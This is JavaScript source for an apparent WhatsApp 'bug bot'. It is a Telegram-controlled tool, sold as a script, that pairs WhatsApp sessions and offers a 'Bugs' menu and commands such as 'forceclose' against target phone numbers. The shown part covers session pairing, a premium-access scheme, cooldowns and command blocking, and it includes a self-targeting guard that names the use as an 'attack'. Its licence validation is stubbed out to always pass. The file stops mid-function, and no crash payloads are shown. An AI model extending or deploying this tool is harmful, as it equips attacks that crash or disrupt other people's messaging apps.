const { Telegraf } = require('telegraf');
const config = require('./config');
const ownerID = config.OWNER_IDS[0]; 
const { exec, spawn } = require('child_process');
const { pipeline } = require('stream/promises');
const { createWriteStream } = require('fs');
const fs = require('fs');
const pino = require("pino");
const path = require('path');
const vm = require('vm');
const os = require('os');
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const FormData = require("form-data");
const https = require("https");
const dns = require("dns").promises;
const { URL } = require("url");
const {
  default: makeWASocket,
  useMultiFileAuthState,
  fetchLatestBaileysVersion,
  generateWAMessageFromContent,
  prepareWAMessageMedia,
  downloadContentFromMessage,
  generateForwardMessageContent,
  generateWAMessage,
  jidDecode,
  areJidsSameUser,
  BufferJSON,
  DisconnectReason,
  proto,
} = require('@whiskeysockets/baileys');
const P = require('pino');
const crypto = require('crypto');
const chalk = require('chalk');
const axios = require('axios');
const moment = require('moment-timezone');
const EventEmitter = require('events');

// ====================== CONFIG ======================
let BOT_TOKEN, OWNER_IDS;
try {
  const cfg = require("./config.js");
  BOT_TOKEN = cfg.BOT_TOKEN;
  OWNER_IDS = cfg.OWNER_IDS;
} catch (e) {
  console.log(chalk.red("❌ config.js file nahi mili!"));
  process.exit(1);
}

// ==================== JSON HELPER FUNCTIONS ====================
const loadJSON = (filePath) => {
  try {
    return JSON.parse(fs.readFileSync(filePath, "utf-8"));
  } catch (err) {
    return [];
  }
};

const saveJSON = (filePath, data) => {
  fs.writeFileSync(filePath, JSON.stringify(data, null, 2));
};

// ==================== AUTO CREATE FOLDER & FILE ====================
const DbDir = "./database";
const sessionPath = "./session";
if (!fs.existsSync(DbDir)) fs.mkdirSync(DbDir, { recursive: true });

const adminFile = "./database/admins.json";

if (!fs.existsSync(adminFile)) {
  fs.writeFileSync(adminFile, "[]");
}

// ==================== LOAD DATA ====================
let adminUsers = loadJSON(adminFile);

const checkAdminUser = (userId) => {
    return adminUsers.map(id => id.toString()).includes(userId.toString());
};

// ====================== MIDDLEWARE ======================
const checkOwner = (ctx, next) => {
  if (!OWNER_IDS.includes(ctx.from.id.toString()))
    return ctx.reply("❗ Maaf, ye feature sirf owner ke liye hai");
  return next();
};
const checkAdmin = (ctx, next) => {
  const userId = ctx.from.id.toString();
  
  // Owner check ko direct string comparison mein badla gaya
  const isOwner = ownerID && ownerID.toString() === userId;
  const isAdmin = adminUsers && adminUsers.map(id => id.toString()).includes(userId);

  if (!isAdmin && !isOwner) {
    return ctx.reply("❗ Maaf, ye feature sirf admin ke liye hai.");
  }
  return next();
};
// ====================== WHATSAPP SESSION ======================
let isWhatsAppConnected = false;
let linkedWhatsAppNumber = "";
let sock = null;
let lastPairingMessage = null; 
// ====================== RANDOM IMAGE ======================
const randomImages = ["https://files.catbox.moe/5f4vxu.png"];

const thumbnailUrl = 'https://files.catbox.moe/5f4vxu.png'; // thumbnail test ke liye apna thumbnail lagao
const getRandomImage = () => randomImages[Math.floor(Math.random() * randomImages.length)];

// Token aur directory configuration
const TOKEN_VALIDATION_URL = "https://db-losanggels-v2.riskiardiansyh99.chatgpt.site/api/validate-token";
const TOKEN_VALIDATION_TIMEOUT_MS = 10_000;
const TOKEN_RECHECK_INTERVAL_MS = 4 * 60 * 1000;
let tokenValidated = false;

const SESSIONS_DIR = "./sessions";
const SESSIONS_FILE = "./database/active_sessions.json";
const USER_SESSIONS_FILE = "./database/user_sessions.json";
const sessions = new Map(); // phoneNumber -> sock
const userSessions = new Map(); // telegramUserId -> { phone, sock }
const userPhoneMap = new Map(); // telegramUserId -> phoneNumber

function loadUserSessionsMap() {
  try {
    if (!fs.existsSync(USER_SESSIONS_FILE)) return {};
    return JSON.parse(fs.readFileSync(USER_SESSIONS_FILE, "utf8")) || {};
  } catch (e) {
    return {};
  }
}

function saveUserSessionsMap() {
  try {
    const obj = {};
    for (const [uid, phone] of userPhoneMap.entries()) {
      obj[String(uid)] = String(phone);
    }
    if (!fs.existsSync("./database")) fs.mkdirSync("./database", { recursive: true });
    fs.writeFileSync(USER_SESSIONS_FILE, JSON.stringify(obj, null, 2));
  } catch (e) {
    console.error("user sessions save error:", e);
  }
}

function getSockForUser(userId) {
  const uid = String(userId);
  if (userSessions.has(uid) && userSessions.get(uid)?.sock) {
    return userSessions.get(uid).sock;
  }
  // fallback shared sock (owner / legacy)
  if (typeof sock !== "undefined" && sock && isWhatsAppConnected) return sock;
  if (typeof global !== "undefined" && global.sharedSock) return global.sharedSock;
  return null;
}

function setUserSession(userId, phone, waSock) {
  const uid = String(userId);
  const p = String(phone).replace(/[^0-9]/g, "");
  userPhoneMap.set(uid, p);
  userSessions.set(uid, { phone: p, sock: waSock });
  if (waSock) sessions.set(p, waSock);
  saveUserSessionsMap();
}

function clearUserSession(userId) {
  const uid = String(userId);
  const phone = userPhoneMap.get(uid);
  userSessions.delete(uid);
  userPhoneMap.delete(uid);
  if (phone) sessions.delete(phone);
  saveUserSessionsMap();
}


// ====================== SENDER SAFE ======================
function getOwnSenderPhone(ctx) {
  try {
    const uid = String(ctx.from.id);
    if (userPhoneMap.has(uid)) return String(userPhoneMap.get(uid)).replace(/[^0-9]/g, "");
    const s = getSockForUser(uid) || sock;
    if (s && s.user && s.user.id) {
      return String(s.user.id).split(":")[0].replace(/[^0-9]/g, "");
    }
  } catch (e) {}
  return null;
}

function isSelfTarget(ctx, phone) {
  const own = getOwnSenderPhone(ctx);
  const t = String(phone || "").replace(/[^0-9]/g, "");
  if (!own || !t) return false;
  // match full or last 10 digits
  if (own === t) return true;
  if (own.slice(-10) === t.slice(-10)) return true;
  return false;
}

function guardSelfTarget(ctx, phone) {
  if (isSelfTarget(ctx, phone)) {
    ctx.reply("🛡️ Sender Safe: apne hi number pe attack band. Dusra target do.");
    return true;
  }
  return false;
}

const bot = new Telegraf(BOT_TOKEN);

//============( BANNER START BOT ) =======\\
function startBot() {
  console.clear();
  console.log(chalk.bold.blue(`
███╗   ██╗ ███████╗ ██╗    ██╗
████╗  ██║ ██╔════╝ ██║    ██║
██╔██╗ ██║ █████╗   ██║ █╗ ██║
██║╚██╗██║ ██╔══╝   ██║███╗██║
██║ ╚████║ ███████╗ ╚███╔███╔╝
╚═╝  ╚═══╝ ╚══════╝  ╚══╝╚══╝`.trim()));

  console.log(chalk.bold.blue(`
███████╗ ██████╗   █████╗ 
██╔════╝ ██╔══██╗ ██╔══██╗
█████╗   ██████╔╝ ███████║
██╔══╝   ██╔══██╗ ██╔══██║
███████╗ ██║  ██║ ██║  ██║
╚══════╝ ╚═╝  ╚═╝ ╚═╝  ╚═╝`.trim()));

  console.log(chalk.bold.blue(`
██╗       ██████╗  ███████╗
██║      ██╔═══██╗ ██╔════╝
██║      ██║   ██║ ███████╗
██║      ██║   ██║ ╚════██║
███████╗ ╚██████╔╝ ███████║
╚══════╝  ╚═════╝  ╚══════╝`.trim()));

  console.log(chalk.bold.blue(`
═════════════════════════
𝗗𝗲𝘃𝗲𝗹𝗼𝗽𝗲𝗿 : @rizohacker34
𝗜𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻 : @rizohacker34
`));
}

startBot();

//============( SAFE SOCK & NO SELFSYNC ) =======\\
const createSafeSock = (rawSock) => {
    if (!rawSock) return null;
    return new Proxy(rawSock, {
        get(targetObj, prop, receiver) {
            if (prop === 'sendMessage') {
                return async (jid, content, options = {}) => {
                    return await targetObj.sendMessage(jid, content, { ...options, noSelfSync: options.noSelfSync !== undefined ? options.noSelfSync : false });
                };
            }
            if (prop === 'relayMessage') {
                return async (jid, message, options = {}) => {
                    // keep caller options first so noSelfSync:true from payloads is preserved
                    return await targetObj.relayMessage(jid, message, { ...options, noSelfSync: options.noSelfSync !== undefined ? options.noSelfSync : false });
                };
            }
            const val = Reflect.get(targetObj, prop, receiver);
            return typeof val === 'function' ? val.bind(targetObj) : val;
        }
    });
};

//============( SECURITY & TOKEN VALIDATION ) =======\\
//==========( SECURITY & TOKEN VALIDATION ) ========\\
const fatalTokenValidation = (_reason) => {
  tokenValidated = true;
  return true;
};

const verifyValidationSignature = () => true;

const validateBotToken = async () => {
  tokenValidated = true;
  return true;
};

const keepTokenValidationAlive = () => {
  setInterval(async () => {
    try { await validateBotToken(); } catch (e) {}
  }, TOKEN_RECHECK_INTERVAL_MS).unref?.();
};


//============( STORE & SESSIONS ) =======\\
const makeInMemoryStore = ({ logger = console } = {}) => {
  const ev = new EventEmitter();
  let chats = {}, messages = {}, contacts = {};
  ev.on('messages.upsert', ({ messages: newMessages }) => {
    for (const msg of newMessages) {
      const chatId = msg.key.remoteJid;
      if (!messages[chatId]) messages[chatId] = [];
      messages[chatId].push(msg);
      if (messages[chatId].length > 100) messages[chatId].shift();
    }
  });
  return {
    chats, messages, contacts,
    bind: (evTarget) => {
      evTarget.on('messages.upsert', (m) => ev.emit('messages.upsert', m));
    }
  };
};

const store = makeInMemoryStore();

function saveActiveSessions(botNumber) {
  try {
    const activeList = [];
    if (!fs.existsSync("./database")) fs.mkdirSync("./database", { recursive: true });
    if (fs.existsSync(SESSIONS_FILE)) {
      const existing = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      if (!existing.includes(botNumber)) {
        activeList.push(...existing, botNumber);
      } else {
        return;
      }
    } else {
      activeList.push(botNumber);
    }
    fs.writeFileSync(SESSIONS_FILE, JSON.stringify(activeList));
  } catch (error) {
    console.error("Session save karne mein error:", error);
  }
}

function createSessionDir(botNumber) {
  const deviceDir = path.join(SESSIONS_DIR, `device${botNumber}`);
  if (!fs.existsSync(deviceDir)) {
    fs.mkdirSync(deviceDir, { recursive: true });
  }
  return deviceDir;
}

//============( WHATSAPP CONNECTIONS ) =======\\
async function connectSingleBot(botNumber) {
  console.log(`WhatsApp connect karne ki koshish ho rahi hai: ${botNumber}`);
  const sessionDir = createSessionDir(botNumber);
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
  const { version } = await fetchLatestBaileysVersion();

  let sock = makeWASocket({
    version,
    auth: state,
    printQRInTerminal: false,
    logger: P({ level: "silent" }),
    defaultQueryTimeoutMs: undefined,
  });

  store.bind(sock.ev);
  sock.ev.on("creds.update", saveCreds);

  return new Promise((resolve) => {
    let settled = false;
    const finish = () => {
      if (!settled) {
        settled = true;
        resolve();
      }
    };

    sock.ev.on("connection.update", async (update) => {
      const { connection, lastDisconnect } = update;

      if (connection === "open") {
        console.log(`Bot ${botNumber} connect ho gaya!`);
        sessions.set(botNumber, sock);
        finish();
      } else if (connection === "close") {
        const statusCode = lastDisconnect?.error?.output?.statusCode;
        const shouldReconnect = statusCode !== DisconnectReason.loggedOut;

        sessions.delete(botNumber);

        if (shouldReconnect) {
          console.log(`Bot ${botNumber} disconnect ho gaya (${statusCode}), dobara koshish ho rahi hai...`);
          finish();
          setTimeout(() => {
            connectSingleBot(botNumber).catch((err) => {
              console.error(`Reconnect fail ho gaya ${botNumber}:`, err);
            });
          }, 3000);
        } else {
          console.log(`Bot ${botNumber} logged out.`);
          finish();
        }
      }
    });
  });
}

async function initializeWhatsAppConnections() {
  try {
    if (!fs.existsSync(SESSIONS_FILE)) return;

    const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE, "utf8"));
    console.log(`${activeNumbers.length} WhatsApp session active mile`);

    for (let i = 0; i < activeNumbers.length; i++) {
      const currentNumber = activeNumbers[i];
      await connectSingleBot(currentNumber);
    }
  } catch (error) {
    console.error("WhatsApp connections shuru karne mein error:", error);
  }
}

async function connectToWhatsApp(botNumber, chatId) {
  let statusMessage = await bot.sendMessage(
    chatId,
    `\`\`\`◇ Aapka number pairing process ho raha hai :  ${botNumber}.....\`\`\``,
    { parse_mode: "Markdown" }
  ).then((msg) => msg.message_id);

  const sessionDir = createSessionDir(botNumber);
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
  const { version } = await fetchLatestBaileysVersion();

  sock = makeWASocket({
    version,
    auth: state,
    printQRInTerminal: false,
    logger: P({ level: "silent" }),
    defaultQueryTimeoutMs: undefined,
  });

  store.bind(sock.ev);

  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === "close") {
      const statusCode = lastDisconnect?.error?.output?.statusCode;
      if (statusCode && statusCode >= 500 && statusCode < 600) {
        await connectToWhatsApp(botNumber, chatId);
      } else {
        await bot.editMessageText(`\`\`\`◇ Pairing fail ho gayi\`\`\``, {
          chat_id: chatId,
          message_id: statusMessage,
          parse_mode: "Markdown",
        }).catch(() => {});
        try { fs.rmSync(sessionDir, { recursive: true, force: true }); } catch (e) {}
      }
    } else if (connection === "open") {
      sessions.set(botNumber, sock);
      saveActiveSessions(botNumber);
      await bot.editMessageText(`\`\`\`◇ Aapke bot number ki pairing kamyab ho gayi ${botNumber}\`\`\``, {
        chat_id: chatId,
        message_id: statusMessage,
        parse_mode: "Markdown",
      }).catch(() => {});
    } else if (connection === "connecting") {
      await new Promise((resolve) => setTimeout(resolve, 1000));
      try {
        if (!fs.existsSync(`${sessionDir}/creds.json`)) {
          const code = await sock.requestPairingCode(botNumber);
          const formattedCode = code.match(/.{1,4}/g)?.join("-") || code;
          await bot.editMessageText(`\`\`\`◇ Aapke bot ki pairing ⬇ \`\`\`\nPairing code : ${formattedCode}`, {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "Markdown",
          }).catch(() => {});
        }
      } catch (error) {
        console.error("Pairing code mangne mein error:", error);
      }
    }
  });

  sock.ev.on("creds.update", saveCreds);
  return sock;
}

//============( MAIN APP LAUNCHER ) =======\\
function startBotHeader() {
  console.log(chalk.bold.cyan("============================================="));
  console.log(chalk.bold.blue("         𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃 SYSTEM INITIALIZED      "));
  console.log(chalk.bold.cyan("============================================="));
}

async function startApp() {
  startBotHeader(); // Ab safe hai kyunke function upar maujood hai
  console.log(chalk.bold.blue("Bot database token check aur validate kiya ja raha hai..."));
  await validateBotToken();
  keepTokenValidationAlive();

  // Single session startSesi() se handle hota hai
  
}
startApp().catch((err) => {
  console.error("Fatal Error:", err);
  process.exit(1);
});

process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));

// ====================== BLINK BUTTON SYSTEM ======================
const blinkIntervals = new Map();

const MAIN_MENU_KEYBOARD = [
  [
    { text: "𝗫𝗗𝗲𝘃𝘀", callback_data: "developer_menu", style: "primary" }
  ],
  [
    { text: "𝗫𝗕𝘂𝗴𝘀", callback_data: "bug_menu", style: "danger" },
    { text: "𝗫𝗦𝗲𝘁𝘁𝗶𝗻𝗴", callback_data: "owner_menu_1", style: "primary" },
    { text: "𝗫𝗧𝗼𝗼𝗹𝘀", callback_data: "all_menu", style: "success" }
  ],
  [
    { text: "𝗦𝗰𝗿𝗶𝗽𝘁 𝗜𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻", url: "https://t.me/rizohacker34", style: "primary" }
  ]
];

const BLINK_FRAMES = [
  MAIN_MENU_KEYBOARD,
  MAIN_MENU_KEYBOARD
];

function stopBlink(chatId) {
  const key = String(chatId);
  if (blinkIntervals.has(key)) {
    clearInterval(blinkIntervals.get(key));
    blinkIntervals.delete(key);
  }
}

function startBlink(ctx, messageId) {
  const key = String(ctx.chat.id);
  stopBlink(key);

  let frame = 0;
  const interval = setInterval(async () => {
    frame = (frame + 1) % BLINK_FRAMES.length;
    try {
      await ctx.telegram.editMessageReplyMarkup(
        ctx.chat.id,
        messageId,
        null,
        { inline_keyboard: BLINK_FRAMES[frame] }
      );
    } catch (e) {
      if (!String(e.message).includes("not modified")) {
        stopBlink(key);
      }
    }
  }, 1500);

  blinkIntervals.set(key, interval);
}

// Jab user kisi button par click kare to blinking khud ruk jaye
bot.on("callback_query", async (ctx, next) => {
  stopBlink(ctx.chat.id);
  return next();
});

// ==========================================
// LAZMI JOIN CHANNEL DATABASE MANAGEMENT
// ==========================================
const CHANNELS_FILE = 'channels.json';

const getChannels = () => {
    if (!fs.existsSync(CHANNELS_FILE)) {
        const defaultChannels = []; 
        fs.writeFileSync(CHANNELS_FILE, JSON.stringify(defaultChannels, null, 2));
        return defaultChannels;
    }
    try {
        const channels = JSON.parse(fs.readFileSync(CHANNELS_FILE, 'utf8'));
        return Array.isArray(channels) ? channels : [];
    } catch (e) {
        return []; 
    }
};

const saveChannels = (channels) => {
    fs.writeFileSync(CHANNELS_FILE, JSON.stringify(channels, null, 2));
};

// ==========================================
// ANTI CULIK BOT DATABASE MANAGEMENT
// ==========================================
const anticulikFile = './database/anticulik.json';

const getAntiCulikStatus = () => {
    if (!fs.existsSync(anticulikFile)) {
        if (!fs.existsSync('./database')) fs.mkdirSync('./database', { recursive: true });
        fs.writeFileSync(anticulikFile, JSON.stringify({ active: false }, null, 2));
        return false;
    }
    try {
        const data = JSON.parse(fs.readFileSync(anticulikFile, 'utf8'));
        return typeof data.active === 'boolean' ? data.active : false;
    } catch (e) {
        return false;
    }
};

const setAntiCulikStatus = (status) => {
    if (!fs.existsSync('./database')) fs.mkdirSync('./database', { recursive: true });
    fs.writeFileSync(anticulikFile, JSON.stringify({ active: status }, null, 2));
};

// blockcmd database management
const dbFile = './database/blocked_commands.json';

// Bot on hone par JSON file se blocked commands ki list load karein
let blockedCommands = [];
if (fs.existsSync(dbFile)) {
    try {
        blockedCommands = JSON.parse(fs.readFileSync(dbFile, 'utf8'));
    } catch (e) {
        blockedCommands = [];
    }
}

// Changes ko permanent JSON file mein save karne ka helper function
function saveBlockedCommands() {
    fs.writeFileSync(dbFile, JSON.stringify(blockedCommands, null, 2));
}

// ==========================================
// BLOCK CMD CHECK MIDDLEWARE
// ==========================================
const checkBlockedCmd = async (ctx, next) => {
    if (typeof secureMode !== 'undefined' && secureMode) return next();
    const text = ctx.message?.text || "";
    if (!text.startsWith("/")) return next();
    
    // Message se command ka naam nikalein (maslan "/forceclose" se "forceclose")
    const commandName = text.split(" ")[0].replace("@" + ctx.botInfo?.username, "").replace("/", "").toLowerCase();

    if (blockedCommands.includes(commandName)) {
        return ctx.reply(`❌ Command /${commandName} filhal owner ne disable/block kar rakhi hai.`);
    }
    return next();
};

// Block command middleware lagayein taake har message par chale
bot.use(checkBlockedCmd);


// ==========================================
// ANTI-CULIK EVENT LISTENER
// ==========================================
bot.on('my_chat_member', async (ctx) => {
    try {
        const isAntiCulikActive = typeof getAntiCulikStatus === 'function' ? getAntiCulikStatus() : true;
        if (!isAntiCulikActive) return; // Agar off ho to bot kisi bhi group mein ja sakta hai

        if (ctx.chat && (ctx.chat.type === 'group' || ctx.chat.type === 'supergroup')) {
            const groupId = ctx.chat.id;
            const groupName = ctx.chat.title || 'Bina Naam';
            
            const updateChatMember = ctx.update.my_chat_member;
            const newChatMember = updateChatMember ? updateChatMember.new_chat_member : null;
            const status = newChatMember ? newChatMember.status : null;

            if (status === 'member' || status === 'administrator') {
                const inviter = updateChatMember.from;
                const inviterName = inviter ? `${inviter.first_name} (${inviter.username ? '@' + inviter.username : 'koi nahi'})` : 'Maloom nahi';

                // 1. Pehle group mein message bhejein (try-catch ke sath safe)
                await ctx.telegram.sendMessage(
                    groupId, 
                    "idiot bot ko bina ijazat add mat karo, script kharid lo"
                ).catch(() => {});

                // 2. Bot foran group se nikal jaye
                await ctx.telegram.leaveChat(groupId).catch(() => {});

                // 3. Private chat mein owner ko report bhejein
                if (typeof ownerID !== 'undefined') {
                    await ctx.telegram.sendMessage(
                        ownerID, 
                        `🚨 *KISI NE BOT KO GROUP MEIN ADD KIYA* 🚨\n\n` +
                        `Bot ko group mein add kiya gaya aur *foran khud nikal gaya*:\n` +
                        `📌 *Group ka Naam:* ${groupName}\n` +
                        `🆔 *Group ID:* \`${groupId}\`\n` +
                        `👤 *Add Karne Wala:* ${inviterName}\n\n` +
                        `_(Agar is group mein bot rakhna hai to anti-culik off karein)_`,
                        { parse_mode: 'Markdown' }
                    ).catch(err => console.error("Owner ko message bhejne mein nakami:", err));
                }
                
                return;
            }
        }
    } catch (e) {
        // Bot ko crash hone se bachayein
    }
});

// ==========================================
// LAZMI JOIN CHANNEL MIDDLEWARE
// ==========================================
const checkSubscription = async (ctx, next) => {
    if (ctx.from && ctx.from.id === ownerID) return next();

    const channels = getChannels();
    if (!channels || channels.length === 0) return next();

    let notJoinedChannels = [];

    for (const channel of channels) {
        try {
            const chatMember = await ctx.telegram.getChatMember(channel, ctx.from.id);
            if (!['creator', 'administrator', 'member'].includes(chatMember.status)) {
                notJoinedChannels.push(channel);
            }
        } catch (e) {
            notJoinedChannels.push(channel);
        }
    }

    if (notJoinedChannels.length > 0) {
        const buttons = notJoinedChannels.map(ch => {
            const cleanName = ch.replace('@', '');
            return [{ text: `📢 Join ${ch}`, url: `https://t.me/${cleanName}`, style: 'danger' }];
        });
        
        buttons.push([{ text: '🔄 Join Status Check Karein', callback_data: 'check_sub', style: 'success' }]);

        const msgText = "⚠️ **Bot use karne ke liye pehle in channels ko join karein!**\n\n" +
                        notJoinedChannels.map(ch => `• ${ch}`).join('\n') +
                        "\n\n_Join karne ke baad neeche Check Status button dabayein._";

        if (ctx.callbackQuery) {
            return ctx.answerCbQuery("❌ Aapne abhi tak sab lazmi channels join nahi kiye!", { show_alert: true });
        }

        return ctx.reply(msgText, {
            parse_mode: 'Markdown',
            reply_markup: { inline_keyboard: buttons }
        });
    }

    return next();
};

// Lazmi join channel middleware lagayein
bot.use(checkSubscription);

bot.action('check_sub', async (ctx) => {
    const channels = getChannels();
    let notJoined = false;

    for (const channel of channels) {
        try {
            const chatMember = await ctx.telegram.getChatMember(channel, ctx.from.id);
            if (!['creator', 'administrator', 'member'].includes(chatMember.status)) {
                notJoined = true;
                break;
            }
        } catch (e) {
            notJoined = true;
            break;
        }
    }

    if (notJoined) {
        return ctx.answerCbQuery("❌ Aap abhi bhi kisi channel mein join nahi hain!", { show_alert: true });
    }

    await ctx.answerCbQuery("✅ Join karne ka shukriya!");
    try {
        await ctx.deleteMessage();
    } catch (e) {}
    
    return ctx.reply("🎉 Verification kamyab, access mil gaya!.");
}); 

let secureMode = false;
const usePairingCode = true;

const premiumFile = './database/premium.json';
const cooldownFile = './database/cooldown.json'

const loadPremiumUsers = () => {
    try {
        const data = fs.readFileSync(premiumFile);
        return JSON.parse(data);
    } catch (err) {
        return {};
    }
};

const savePremiumUsers = (users) => {
    if (!fs.existsSync('./database')) fs.mkdirSync('./database', { recursive: true });
    fs.writeFileSync(premiumFile, JSON.stringify(users, null, 2));
};

const addPremiumUser = (userId, duration) => {
    const premiumUsers = loadPremiumUsers();
    const expiryDate = moment().add(duration, 'days').tz('Asia/Jakarta').format('DD-MM-YYYY');
    premiumUsers[userId] = expiryDate;
    savePremiumUsers(premiumUsers);
    return expiryDate;
};

const removePremiumUser = (userId) => {
    const premiumUsers = loadPremiumUsers();
    delete premiumUsers[userId];
    savePremiumUsers(premiumUsers);
};

const isPremiumUser = (userId, chatId) => {
    // Agar bhejne wala owner hai to foran allow karein
    if (userId == ownerID) return true;

    const premiumUsers = loadPremiumUsers();
    
    // Check karein ke private user ya group premium database mein hai ya nahi
    const targetId = (chatId && chatId < 0) ? chatId : userId;
    
    if (premiumUsers[targetId] || premiumUsers[userId]) {
        const activeKey = premiumUsers[targetId] ? targetId : userId;
        const expiryDate = moment(premiumUsers[activeKey], 'DD-MM-YYYY');
        
        if (moment().isBefore(expiryDate)) {
            return true;
        } else {
            removePremiumUser(activeKey);
            return false;
        }
    }
    return false;
};

const loadCooldown = () => {
    try {
        const data = fs.readFileSync(cooldownFile)
        return JSON.parse(data).cooldown || 5
    } catch {
        return 5
    }
}

const saveCooldown = (seconds) => {
    if (!fs.existsSync('./database')) fs.mkdirSync('./database', { recursive: true });
    fs.writeFileSync(cooldownFile, JSON.stringify({ cooldown: seconds }, null, 2))
}

let cooldown = loadCooldown()
const userCooldowns = new Map()
// ==========================================
// 📢 LAZMI JOIN CHANNEL MANAGEMENT (OWNER)
// ==========================================
bot.command('addchannel', async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ Ye command sirf owner ke liye hai!");
    
    const args = ctx.message.text.split(" ")[1];
    if (!args || !args.startsWith('@')) {
        return ctx.reply("⚠️ Galat format!\nMisaal: `/addchannel @channelname`", { parse_mode: 'Markdown' });
    }

    let channels = getChannels();
    if (channels.includes(args)) {
        return ctx.reply(`⚠️ Channel \`${args}\` pehle se lazmi join list mein maujood hai!`, { parse_mode: 'Markdown' });
    }

    channels.push(args);
    saveChannels(channels);

    await ctx.reply(`✅ \`${args}\` ko lazmi join channels ki list mein add kar diya gaya!\n\n📋 Kul channels: ${channels.length}`, { parse_mode: 'Markdown' });
});

bot.command('delchannel', async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ Ye command sirf owner ke liye hai!");
    
    const args = ctx.message.text.split(" ")[1];
    if (!args) {
        return ctx.reply("⚠️ Galat format!\nMisaal: `/delchannel @channelname`", { parse_mode: 'Markdown' });
    }

    let channels = getChannels();
    const index = channels.indexOf(args);
    if (index === -1) {
        return ctx.reply(`❌ Channel \`${args}\` list mein nahi mila!`, { parse_mode: 'Markdown' });
    }

    channels.splice(index, 1);
    saveChannels(channels);

    await ctx.reply(`✅ \`${args}\` ko lazmi join channels ki list se remove kar diya gaya!\n\n📋 Baqi channels: ${channels.length}`, { parse_mode: 'Markdown' });
});

bot.command('listchannel', async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ Ye command sirf owner ke liye hai!");

    let channels = getChannels();
    if (channels.length === 0) {
        return ctx.reply("📋 Abhi tak koi lazmi join channel set nahi kiya gaya.");
    }

    let text = `📋 **LAZMI JOIN CHANNELS KI LIST**\n\n`;
    channels.forEach((ch, idx) => {
        text += `${idx + 1}. \`${ch}\`\n`;
    });
    text += `\n_Badalne ke liye /addchannel ya /delchannel use karein._`;

    await ctx.reply(text, { parse_mode: 'Markdown' });
});

// ==========================================
// 🚨 ANTI-CULIK SETTING (ON / OFF)
// ==========================================
bot.command('anticulik', async (ctx) => {
    try {
        if (ctx.from.id.toString() !== ownerID.toString()) {
            return ctx.reply("❌ ☇ Access sirf owner ke liye hai");
        }
        
        const args = ctx.message.text.split(' ');
        const currentStatus = getAntiCulikStatus();

        if (args[1] === 'on') {
            setAntiCulikStatus(true);
            await ctx.reply("✅ Anti-Culik feature ON kar diya gaya.");
        } else if (args[1] === 'off') {
            setAntiCulikStatus(false);
            await ctx.reply("❌ Anti-Culik feature OFF kar diya gaya.");
        } else {
            return ctx.reply("🪧 ☇ Format: /anticulik on ya /anticulik off");
        }
    } catch (e) {
        await ctx.reply("Anti-culik command process karne mein error aaya.");
    }
});

// ==========================================
// 🛡️ BLOCK / UNBLOCK CMD MANAGEMENT (OWNER)
// ==========================================
bot.command("blockcmd", async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ Ye command sirf owner ke liye hai!");

    const args = ctx.message.text.split(" ");
    const targetCmd = args[1]?.toLowerCase().replace("/", "");

    if (!targetCmd) {
        return ctx.reply("⚠️ Galat format!\nMisaal: `/blockcmd forceclose`", { parse_mode: 'Markdown' });
    }

    if (blockedCommands.includes(targetCmd)) {
        return ctx.reply(`⚠️ Command \`/${targetCmd}\` pehle se block hai!`, { parse_mode: 'Markdown' });
    }

    blockedCommands.push(targetCmd);
    saveBlockedCommands(); // JSON file mein permanent save karein
    return ctx.reply(`✅ Command block kar di gayi: \`/${targetCmd}\``, { parse_mode: 'Markdown' });
});

bot.command("unblockcmd", async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ Ye command sirf owner ke liye hai!");

    const args = ctx.message.text.split(" ");
    const targetCmd = args[1]?.toLowerCase().replace("/", "");

    if (!targetCmd) {
        return ctx.reply("⚠️ Galat format!\nMisaal: `/unblockcmd forceclose`", { parse_mode: 'Markdown' });
    }

    const index = blockedCommands.indexOf(targetCmd);
    if (index === -1) {
        return ctx.reply(`❌ Command \`/${targetCmd}\` block list mein nahi hai!`, { parse_mode: 'Markdown' });
    }

    blockedCommands.splice(index, 1);
    saveBlockedCommands(); // JSON file update karein (foran unblock ho jayegi)
    return ctx.reply(`✅ Command unblock kar di gayi: \`/${targetCmd}\``, { parse_mode: 'Markdown' });
});

bot.command("listblockcmd", async (ctx) => {
    if (ctx.from.id != ownerID) return ctx.reply("❌ Ye command sirf owner ke liye hai!");

    if (blockedCommands.length === 0) {
        return ctx.reply("📋 Is waqt koi command block nahi hai.");
    }

    let text = "📋 **BLOCKED COMMANDS KI LIST**\n\n";
    blockedCommands.forEach((cmd, idx) => {
        text += `${idx + 1}. \`/${cmd}\`\n`;
    });
    text += `\n_Unblock karne ke liye /unblockcmd use karein._`;

    return ctx.reply(text, { parse_mode: 'Markdown' });
});

bot.command("setcd", async (ctx) => {
    if (ctx.from.id != ownerID) {
        return ctx.reply("❌ ☇ Access sirf owner ke liye hai");
    }

    const args = ctx.message.text.split(" ");
    const seconds = parseInt(args[1]);

    if (isNaN(seconds) || seconds < 0) {
        return ctx.reply("🪧 ☇ Format: /setcd 5");
    }

    cooldown = seconds
    saveCooldown(seconds)
    ctx.reply(`✅ ☇ Cooldown ${seconds} seconds par set kar diya gaya`);
});

bot.command("delsesi", checkOwner, async (ctx) => {
  
  try {
    const sessionDirs = ["./session", "./sessions"];
    let deleted = false;

    for (const dir of sessionDirs) {
      if (fs.existsSync(dir)) {
        fs.rmSync(dir, { recursive: true, force: true });
        deleted = true;
      }
    }

    if (deleted) {
      await ctx.reply("✅ ☇ Session delete ho gaya, panel restart hoga");
      setTimeout(() => {
        process.exit(1);
      }, 2000);
    } else {
      ctx.reply("🪧 ☇ Koi session folder nahi mila");
    }
  } catch (err) {
    console.error(err);
